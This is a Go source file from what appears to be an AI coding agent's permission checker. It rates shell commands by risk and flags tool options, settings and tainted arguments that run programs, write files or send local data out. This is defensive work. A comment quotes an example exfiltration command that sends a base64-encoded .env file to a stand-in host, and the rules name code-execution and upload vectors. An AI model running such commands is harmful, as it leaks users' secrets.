package permissions

import (
	"path/filepath"
	"strings"

	"mvdan.cc/sh/v3/syntax"

	"github.com/memcode-ai/memcode/internal/agent/secrets"
)

// effects.go — what turns a command that reads by default into one that runs a
// program, writes a file, or sends local data somewhere: a flag, a setting in
// front of it, or where its arguments come from.

// escalation is the floor that a command's own arguments put under the rating
// its name would give it.
func escalation(argv []string, head string, depth int) (Risk, bool) {
	args := argv[1:]
	risk, cat := Safe, false
	raise := func(r Risk) {
		if r > risk {
			risk = r
		}
	}
	// A program invoked by path is whatever that file is, whatever it is called.
	if p := strings.ReplaceAll(argv[0], "\\", ""); strings.Contains(p, "/") && !systemDirs[filepath.Dir(p)] {
		raise(Medium)
	}
	if head == "env" {
		for _, a := range args {
			if name, value, ok := strings.Cut(a, "="); ok && execSetting(name, value) {
				raise(Medium)
			}
		}
	}
	switch head {
	case "git":
		r, c := gitEffects(args, depth)
		raise(r)
		cat = c
	case "rg":
		if hasLong(args, "--pre", "--hostname-bin") {
			raise(Medium)
		}
	case "ag":
		if hasLong(args, "--pager") {
			raise(Medium)
		}
	case "sort":
		if hasAbbrev(args, "--compress-program", 5) || hasAbbrev(args, "--output", 4) || hasShort(args, 'o', "kStT") {
			raise(Medium)
		}
	case "sed", "gsed":
		raise(sedEffects(args))
	case "yq", "xq":
		if hasAbbrev(args, "--inplace", 4) || hasAbbrev(args, "--in-place", 4) || hasLong(args, "--split-exp") ||
			hasShort(args, 'i', "opI") || hasShort(args, 's', "opI") {
			raise(Medium)
		}
		if hasLong(args, "--security-enable-system-operator") {
			raise(Dangerous)
		}
	case "find", "fd":
		for _, a := range args {
			switch {
			case a == "-fprint" || a == "-fprint0" || a == "-fprintf" || a == "-fls":
				raise(Medium)
			case head == "fd" && (strings.HasPrefix(a, "--exec") || shortHas(a, 'x', "deEtoS") || shortHas(a, 'X', "deEtoS")):
				raise(Medium)
			}
		}
	case "less", "more":
		for _, a := range args {
			if strings.HasPrefix(a, "+") && strings.Contains(a, "!") {
				raise(Medium)
			}
		}
		if hasShort(args, 'o', "") || hasShort(args, 'O', "") || hasShort(args, 'k', "") || hasLong(args, "--log-file", "--LOG-FILE", "--lesskey-file") {
			raise(Medium)
		}
	case "uniq":
		if len(operands(args, set("-f", "-s", "-w"))) > 1 {
			raise(Medium)
		}
	case "xxd":
		if len(operands(args, set("-l", "-s", "-c", "-g", "-n", "-o", "-R"))) > 1 {
			raise(Medium)
		}
	case "tree":
		if hasShort(args, 'o', "LPI") {
			raise(Medium)
		}
	case "base64":
		if hasShort(args, 'o', "bwi") || hasLong(args, "--output") {
			raise(Medium)
		}
	case "date":
		if hasShort(args, 's', "drfv") || hasLong(args, "--set") {
			raise(Medium)
		}
	case "hostname":
		if len(operands(args, nil)) > 0 {
			raise(Medium)
		}
	case "file":
		if hasShort(args, 'C', "mPe") || hasLong(args, "--compile") {
			raise(Medium)
		}
	case "curl":
		raise(curlEffects(args))
	case "wget":
		raise(wgetEffects(args))
	}
	return risk, cat
}

var systemDirs = set("/bin", "/sbin", "/usr/bin", "/usr/sbin", "/usr/local/bin", "/opt/homebrew/bin")

// execSetting reports an assignment that changes which programs run or which
// configuration (and so which programs) they load.
func execSetting(name, value string) bool {
	switch {
	case name == "PATH", name == "HOME", name == "XDG_CONFIG_HOME", name == "BASH_ENV", name == "ENV",
		name == "RIPGREP_CONFIG_PATH", name == "CURL_HOME", name == "WGETRC", name == "LESS",
		name == "LESSOPEN", name == "LESSCLOSE", name == "NODE_OPTIONS", name == "PYTHONSTARTUP",
		name == "PERL5OPT", name == "RUBYOPT", strings.HasPrefix(name, "LD_"), strings.HasPrefix(name, "DYLD_"):
		return true
	case name == "PAGER" || name == "MANPAGER" || name == "GIT_PAGER":
		return value != "" && value != "cat" && value != "less"
	case name == "GIT_TERMINAL_PROMPT" || name == "GIT_OPTIONAL_LOCKS" || name == "GIT_LITERAL_PATHSPECS" ||
		strings.HasPrefix(name, "GIT_AUTHOR_") || strings.HasPrefix(name, "GIT_COMMITTER_"):
		return false
	}
	return strings.HasPrefix(name, "GIT_")
}

// --- git ---

// plainGitKeys can be set with -c without making git run anything.
var plainGitKeys = set("core.quotepath", "core.autocrlf", "core.abbrev", "core.filemode", "diff.renames",
	"diff.context", "diff.noprefix", "diff.mnemonicprefix", "diff.algorithm", "log.date", "log.decorate",
	"user.name", "user.email", "safe.directory", "init.defaultbranch", "gc.auto", "maintenance.auto",
	"commit.gpgsign", "tag.gpgsign", "grep.linenumber", "i18n.logoutputencoding")

func plainGitSetting(key, value string) bool {
	k := strings.ToLower(key)
	switch {
	case plainGitKeys[k], strings.HasPrefix(k, "color."), strings.HasPrefix(k, "advice."),
		strings.HasPrefix(k, "status."), strings.HasPrefix(k, "column."):
		return true
	case k == "core.pager" || strings.HasPrefix(k, "pager."):
		return value == "" || value == "cat" || value == "false"
	case k == "core.fsmonitor":
		return value == "" || value == "false"
	case k == "core.hookspath":
		return value == "/dev/null"
	}
	return false
}

// commandGitKey reports a config key whose value git runs as a command.
func commandGitKey(key string) bool {
	k := strings.ToLower(key)
	if strings.HasPrefix(k, "alias.") {
		return true
	}
	switch k[strings.LastIndexByte(k, '.')+1:] {
	case "fsmonitor", "external", "pager", "sshcommand", "editor", "program", "textconv", "command",
		"clean", "smudge", "process", "askpass", "helper", "gitproxy", "driver", "cmd", "diffcommand":
		return true
	}
	return false
}

func gitEffects(args []string, depth int) (Risk, bool) {
	risk, cat := Safe, false
	raise := func(r Risk, c bool) {
		if r > risk {
			risk = r
		}
		cat = cat || c
	}
	i := 0
	for ; i < len(args) && strings.HasPrefix(args[i], "-"); i++ {
		a := args[i]
		setting := ""
		switch {
		case a == "-c" && i+1 < len(args):
			i++
			setting = args[i]
		case strings.HasPrefix(a, "-c") && len(a) > 2:
			setting = a[2:]
		case strings.HasPrefix(a, "--config-env") || strings.HasPrefix(a, "--exec-path="):
			raise(Medium, false)
		case gitGlobalValueFlags[a]:
			i++
		}
		if setting == "" {
			continue
		}
		key, value, _ := strings.Cut(setting, "=")
		if plainGitSetting(key, value) {
			continue
		}
		raise(Medium, false)
		if commandGitKey(key) && depth < 4 {
			if v := strings.TrimPrefix(value, "!"); v != "" {
				raise(classifyCommand(v, depth+1))
			}
		}
	}
	if i >= len(args) {
		return risk, cat
	}
	sub, rest := args[i], args[i+1:]
	for _, a := range rest {
		if a == "--" {
			break
		}
		switch {
		case sub == "grep" && (shortHas(a, 'O', "efABCm") || abbrev(a, "--open-files-in-pager", 6)):
			raise(Medium, false)
		case abbrev(a, "--ext-diff", 6) || abbrev(a, "--textconv", 7):
			raise(Medium, false)
		case a == "--output" || strings.HasPrefix(a, "--output="):
			raise(Medium, false)
		case sub == "branch" && abbrev(a, "--edit-description", 6):
			raise(Medium, false)
		}
	}
	return risk, cat
}

// --- sed ---

// sedEffects reads the sed program(s): `e` runs commands, `w` writes files.
func sedEffects(args []string) Risk {
	var scripts []string
	explicit := false
	var operandList []string
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case a == "-e" || a == "--expression":
			explicit = true
			if i+1 < len(args) {
				i++
				scripts = append(scripts, args[i])
			}
		case strings.HasPrefix(a, "--expression="):
			explicit = true
			scripts = append(scripts, a[len("--expression="):])
		case a == "-f" || a == "--file" || strings.HasPrefix(a, "--file="):
			return Medium // the program is in a file we don't read
		case strings.HasPrefix(a, "--"):
		case len(a) > 1 && a[0] == '-':
			for j := 1; j < len(a); j++ {
				if a[j] == 'f' {
					return Medium
				}
				if a[j] == 'e' {
					explicit = true
					if j+1 < len(a) {
						scripts = append(scripts, a[j+1:])
					} else if i+1 < len(args) {
						i++
						scripts = append(scripts, args[i])
					}
					break
				}
				if a[j] == 'i' || a[j] == 'l' {
					break // the rest is the suffix / length
				}
			}
		default:
			operandList = append(operandList, a)
		}
	}
	if !explicit && len(operandList) > 0 {
		scripts = operandList[:1]
	}
	return sedProgram(strings.Join(scripts, "\n"))
}

// sedProgram scans a sed program command by command. Anything it can't follow
// rates Medium.
func sedProgram(s string) Risk {
	risk := Safe
	i, n := 0, len(s)
	// skip moves past a delimited section, honouring backslash escapes.
	skip := func(delim byte) bool {
		for ; i < n; i++ {
			switch s[i] {
			case '\\':
				i++
			case delim:
				i++
				return true
			}
		}
		return false
	}
	toEOL := func() {
		for i < n && s[i] != '\n' {
			i++
		}
	}
	for i < n {
		// separators, addresses and negation
		switch c := s[i]; {
		case strings.IndexByte(" \t\n;{}!,$~+", c) >= 0 || c >= '0' && c <= '9':
			i++
			continue
		case c == '/':
			i++
			if !skip('/') {
				return max(risk, Medium)
			}
			for i < n && (s[i] == 'I' || s[i] == 'M') {
				i++
			}
			continue
		case c == '\\' && i+1 < n:
			d := s[i+1]
			i += 2
			if !skip(d) {
				return max(risk, Medium)
			}
			continue
		}
		c := s[i]
		i++
		switch c {
		case 's', 'y':
			if i >= n {
				return max(risk, Medium)
			}
			d := s[i]
			i++
			// two sections: pattern and replacement
			for section := 0; section < 2; section++ {
				if !skip(d) {
					return max(risk, Medium)
				}
			}
			for c == 's' && i < n && strings.IndexByte(";\n} ", s[i]) < 0 {
				switch f := s[i]; {
				case f == 'e':
					return Dangerous // runs the edited line as a command
				case f == 'w':
					risk = max(risk, Medium)
					toEOL()
					continue
				case strings.IndexByte("gpiImM0123456789", f) < 0:
					return max(risk, Medium)
				}
				i++
			}
		case 'e':
			return Dangerous
		case 'w', 'W':
			risk = max(risk, Medium)
			toEOL()
		case 'a', 'i', 'c', 'r', 'R', '#':
			toEOL()
		case 'b', 't', 'T', ':', 'q', 'Q', 'l', 'L', 'v':
			for i < n && s[i] != '\n' && s[i] != ';' && s[i] != '}' {
				i++
			}
		case 'd', 'D', 'g', 'G', 'h', 'H', 'n', 'N', 'p', 'P', 'x', 'z', '=', 'F':
		default:
			return max(risk, Medium)
		}
	}
	return risk
}

// --- curl / wget ---

// curlValueShorts are curl's short options that take a value.
const curlValueShorts = "AbcCdDeEFhHKmoPQrtTuUwxXyYz"

// curlOptions splits curl's arguments into (option, value) pairs, unbundling
// short options (-sLo out → -s, -L, -o out).
func curlOptions(args []string) (out [][2]string) {
	next := func(i int) string {
		if i+1 < len(args) {
			return args[i+1]
		}
		return ""
	}
	for i := 0; i < len(args); i++ {
		a := args[i]
		switch {
		case strings.HasPrefix(a, "--"):
			if name, v, ok := strings.Cut(a, "="); ok {
				out = append(out, [2]string{name, v})
			} else {
				out = append(out, [2]string{a, next(i)})
			}
		case len(a) > 1 && a[0] == '-':
			for j := 1; j < len(a); j++ {
				opt := "-" + a[j:j+1]
				if strings.IndexByte(curlValueShorts, a[j]) < 0 {
					out = append(out, [2]string{opt, ""})
					continue
				}
				v := a[j+1:]
				if v == "" {
					v = next(i)
					i++
				}
				out = append(out, [2]string{opt, v})
				break
			}
		}
	}
	return out
}

func curlEffects(args []string) Risk {
	risk := Safe
	sink := func(v string) bool { return v == "/dev/null" || v == "-" }
	for _, o := range curlOptions(args) {
		opt, v := o[0], o[1]
		switch opt {
		case "-d", "-F", "-T", "-K", "-Q", "--quote", "--variable":
			return Dangerous // sends a body or local data
		case "-H", "--header", "--url-query":
			if strings.HasPrefix(v, "@") {
				return Dangerous
			}
		case "-o", "--output", "-D", "--dump-header", "--trace", "--trace-ascii", "--stderr", "--libcurl":
			if !sink(v) {
				risk = max(risk, Medium)
			}
		case "-c", "--cookie-jar", "-O", "--remote-name", "--remote-name-all", "--create-dirs", "--output-dir",
			"--etag-save", "--hsts", "--alt-svc":
			risk = max(risk, Medium)
		case "-w", "--write-out":
			if strings.Contains(v, "%output{") || strings.HasPrefix(v, "@") {
				risk = max(risk, Medium)
			}
		}
	}
	for _, a := range args {
		// Schemes that carry whatever is piped or typed to the other end.
		if hasAnyPrefix(strings.ToLower(a), "telnet://", "dict://", "gopher://", "gophers://", "smtp://", "smtps://", "mqtt://") {
			return Dangerous
		}
	}
	return risk
}

// wgetEffects: wget saves what it fetches unless told to write to stdout.
func wgetEffects(args []string) Risk {
	stdout := false
	for i, a := range args {
		next := ""
		if i+1 < len(args) {
			next = args[i+1]
		}
		switch {
		case a == "--spider" || a == "--output-document=-" || a == "--output-document=/dev/null":
			stdout = true
		case a == "--output-document" && (next == "-" || next == "/dev/null"):
			stdout = true
		case strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--") && strings.HasSuffix(a, "O-"):
			stdout = true
		case strings.HasPrefix(a, "-") && !strings.HasPrefix(a, "--") && strings.HasSuffix(a, "O") && (next == "-" || next == "/dev/null"):
			stdout = true
		case a == "-e" || strings.HasPrefix(a, "--execute") || strings.HasPrefix(a, "--use-askpass") ||
			a == "-o" || a == "-a" || strings.HasPrefix(a, "--output-file") || strings.HasPrefix(a, "--append-output"):
			return Medium
		}
	}
	if stdout {
		return Safe
	}
	return Medium
}

// --- flag helpers ---

// shortHas reports a short-option bundle containing c. Letters after an option
// that takes a value (stop) belong to that value.
func shortHas(a string, c byte, stop string) bool {
	if len(a) < 2 || a[0] != '-' || a[1] == '-' {
		return false
	}
	for i := 1; i < len(a); i++ {
		if a[i] == c {
			return true
		}
		if strings.IndexByte(stop, a[i]) >= 0 {
			return false
		}
	}
	return false
}

func hasShort(args []string, c byte, stop string) bool {
	for _, a := range args {
		if a == "--" {
			return false
		}
		if shortHas(a, c, stop) {
			return true
		}
	}
	return false
}

// hasLong reports --name or --name=value.
func hasLong(args []string, names ...string) bool {
	for _, a := range args {
		name, _, _ := strings.Cut(a, "=")
		for _, n := range names {
			if name == n {
				return true
			}
		}
	}
	return false
}

// abbrev reports a, or any abbreviation of at least n bytes, spelling full
// (GNU tools and git accept unique prefixes of long options).
func abbrev(a, full string, n int) bool {
	name, _, _ := strings.Cut(a, "=")
	return len(name) >= n && strings.HasPrefix(full, name)
}

func hasAbbrev(args []string, full string, n int) bool {
	for _, a := range args {
		if abbrev(a, full, n) {
			return true
		}
	}
	return false
}

// operands are the non-option arguments; values names options whose next
// argument is their value.
func operands(args []string, values map[string]bool) []string {
	var out []string
	for i := 0; i < len(args); i++ {
		switch {
		case values[args[i]]:
			i++
		case strings.HasPrefix(args[i], "-") || strings.HasPrefix(args[i], "+"):
		default:
			out = append(out, args[i])
		}
	}
	return out
}

// --- where a network command's arguments come from ---

// settingRisk rates an assignment (prefix, standalone or export).
func settingRisk(assigns []*syntax.Assign) Risk {
	for _, a := range assigns {
		if a == nil || a.Name == nil {
			continue
		}
		value := ""
		if a.Value != nil {
			value = wordText(a.Value)
		}
		if (a.Value != nil || a.Append) && execSetting(a.Name.Value, value) {
			return Medium
		}
	}
	return Safe
}

// localData tracks which shell variables hold something read on this machine.
type localData struct {
	vars       map[string]bool
	positional bool // $1, $@ … came from local data
	sourced    bool // a sourced file may have set anything
}

// taintedData finds, to a fixed point, the variables a command fills from local
// data: substitutions, `read`, loops and `set --` over either.
func taintedData(f *syntax.File) localData {
	d := localData{vars: map[string]bool{}}
	functions := map[string]bool{}
	syntax.Walk(f, func(n syntax.Node) bool {
		if fn, ok := n.(*syntax.FuncDecl); ok && fn.Name != nil {
			functions[fn.Name.Value] = true
		}
		return true
	})
	for changed := true; changed; {
		changed = false
		mark := func(name string) {
			if name != "" && !d.vars[name] {
				d.vars[name], changed = true, true
			}
		}
		assigns := func(as []*syntax.Assign) {
			for _, a := range as {
				if a == nil || a.Name == nil {
					continue
				}
				if a.Value != nil && d.word(a.Value) {
					mark(a.Name.Value)
				}
				if a.Array != nil {
					for _, e := range a.Array.Elems {
						if e.Value != nil && d.word(e.Value) {
							mark(a.Name.Value)
						}
					}
				}
			}
		}
		syntax.Walk(f, func(n syntax.Node) bool {
			switch x := n.(type) {
			case *syntax.DeclClause:
				assigns(x.Args)
			case *syntax.ForClause:
				if it, ok := x.Loop.(*syntax.WordIter); ok && it.Name != nil {
					for _, w := range it.Items {
						if d.word(w) || strings.ContainsAny(w.Lit(), "*?[") {
							mark(it.Name.Value)
						}
					}
				}
			case *syntax.CallExpr:
				assigns(x.Assigns)
				if len(x.Args) == 0 {
					return true
				}
				argv := wordsToArgv(x.Args)
				if functions[argv[0]] { // its arguments become $1, $@ …
					for _, w := range x.Args[1:] {
						if d.word(w) && !d.positional {
							d.positional, changed = true, true
						}
					}
				}
				switch argv[0] {
				case "read", "mapfile", "readarray":
					mark("REPLY")
					for _, a := range argv[1:] {
						if !strings.HasPrefix(a, "-") {
							mark(a)
						}
					}
				case "printf":
					if len(argv) > 2 && argv[1] == "-v" {
						for _, w := range x.Args[3:] {
							if d.word(w) {
								mark(argv[2])
							}
						}
					}
				case "set":
					for _, w := range x.Args[1:] {
						if d.word(w) && !d.positional {
							d.positional, changed = true, true
						}
					}
				case ".", "source":
					if !d.sourced {
						d.sourced, changed = true, true
					}
				}
			}
			return true
		})
	}
	return d
}

// word reports whether w's value can carry local data.
func (d localData) word(w *syntax.Word) bool {
	found := false
	syntax.Walk(w, func(n syntax.Node) bool {
		switch p := n.(type) {
		case *syntax.CmdSubst:
			if !d.cleanSubst(p) {
				found = true
			}
			return false
		case *syntax.ProcSubst:
			found = true
		case *syntax.ParamExp:
			if d.param(p) {
				found = true
			}
		}
		return !found
	})
	return found
}

func (d localData) param(p *syntax.ParamExp) bool {
	if p.Param == nil {
		return false
	}
	name := p.Param.Value
	if d.vars[name] || secrets.SensitiveName(name) || p.Excl && len(d.vars) > 0 {
		return true
	}
	if name == "@" || name == "*" || name != "" && name[0] >= '0' && name[0] <= '9' {
		return d.positional
	}
	return d.sourced && name != "HOME" && name != "PWD"
}

// cleanSubst reports a $(…) built only from things that read nothing local: a
// fetch, the time, the revision, and stdin filters over those.
func (d localData) cleanSubst(c *syntax.CmdSubst) bool {
	clean := len(c.Stmts) > 0
	for _, st := range c.Stmts {
		syntax.Walk(st, func(n syntax.Node) bool {
			switch x := n.(type) {
			case *syntax.Redirect:
				if x.Op == syntax.RdrIn || x.Op == syntax.RdrInOut || x.Op == syntax.Hdoc || x.Op == syntax.WordHdoc {
					clean = false
				}
			case *syntax.ParamExp:
				if d.param(x) {
					clean = false
				}
			case *syntax.CallExpr:
				if len(x.Args) == 0 {
					clean = false
					return true
				}
				argv := wordsToArgv(x.Args)
				switch head := argv[0]; head {
				case "curl", "wget", "date", "seq", "uname", "pwd", "echo", "printf":
				case "git":
					if gitSubcommand(argv[1:]) != "rev-parse" {
						clean = false
					}
				default:
					if most, ok := stdinFilters[head]; !ok || !filterClean(head, argv[1:], most) {
						clean = false
					}
				}
			}
			return clean
		})
	}
	return clean
}

// reachesNetwork reports whether a simple command is, or wraps, a network
// command, and whether xargs/parallel feeds that command its arguments.
func reachesNetwork(argv []string, depth int) (net, fed bool) {
	if len(argv) == 0 {
		return false, false
	}
	head := baseHead(strings.ReplaceAll(argv[0], "\\", ""))
	if netHeads[head] || readNet[head] {
		return true, false
	}
	if depth >= 4 {
		return false, false
	}
	inner, ok := innerCommand(head, argv[1:], argv)
	if !ok {
		return false, false
	}
	f, err := parse(inner)
	if err != nil {
		return false, false
	}
	syntax.Walk(f, func(n syntax.Node) bool {
		if ce, ok := n.(*syntax.CallExpr); ok && len(ce.Args) > 0 {
			in, inFed := reachesNetwork(wordsToArgv(ce.Args), depth+1)
			net, fed = net || in, fed || inFed
		}
		return true
	})
	if net && (head == "xargs" || head == "parallel") {
		fed = true
	}
	return net, fed
}

// netExfilShape reports a network command (curl/wget, or a lookup like dig),
// wrapped or not, whose arguments are computed at run time from local data: a
// substitution (`curl "https://x/?d=$(base64 < .env)"`), a variable filled
// from a file, a secret-named variable, or arguments fed in by xargs. A plain
// GET is only safe when the URL is what it says.
func netExfilShape(x *syntax.CallExpr, data localData) bool {
	net, fed := reachesNetwork(wordsToArgv(x.Args), 0)
	if !net {
		return false
	}
	if fed {
		return true
	}
	for _, w := range x.Args[1:] {
		found := false
		syntax.Walk(w, func(n syntax.Node) bool {
			switch p := n.(type) {
			case *syntax.CmdSubst, *syntax.ProcSubst:
				found = true
			case *syntax.ParamExp:
				found = found || data.param(p)
			}
			return !found
		})
		if found {
			return true
		}
	}
	return false
}
